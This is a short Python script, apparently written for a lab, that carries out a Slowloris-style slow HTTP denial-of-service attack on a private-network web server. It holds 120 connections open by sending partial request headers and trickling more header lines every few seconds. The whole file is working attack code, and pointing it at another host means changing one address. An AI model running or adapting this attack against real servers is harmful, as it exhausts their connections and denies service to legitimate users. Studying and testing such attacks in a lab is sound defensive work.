# -*- coding: utf-8 -*-
"""Minimal Slowloris-like slow HTTP DoS against the lab victim only."""
import socket, time
TARGET='192.168.64.2'; PORT=80; N=120; HOLD=45
socks=[]
for i in range(N):
    try:
        s=socket.create_connection((TARGET,PORT),timeout=2)
        s.sendall(b'GET / HTTP/1.1\r\nHost: 192.168.64.2\r\nX-pad: ' + b'a'*1 + b'\r\n')
        socks.append(s)
    except Exception:
        pass
print('opened',len(socks),flush=True)
end=time.time()+HOLD
while time.time()<end:
    time.sleep(5)
    for s in socks:
        try: s.sendall(b'X-a: b\r\n')
        except Exception: pass
for s in socks:
    try: s.close()
    except Exception: pass
print('closed',flush=True)
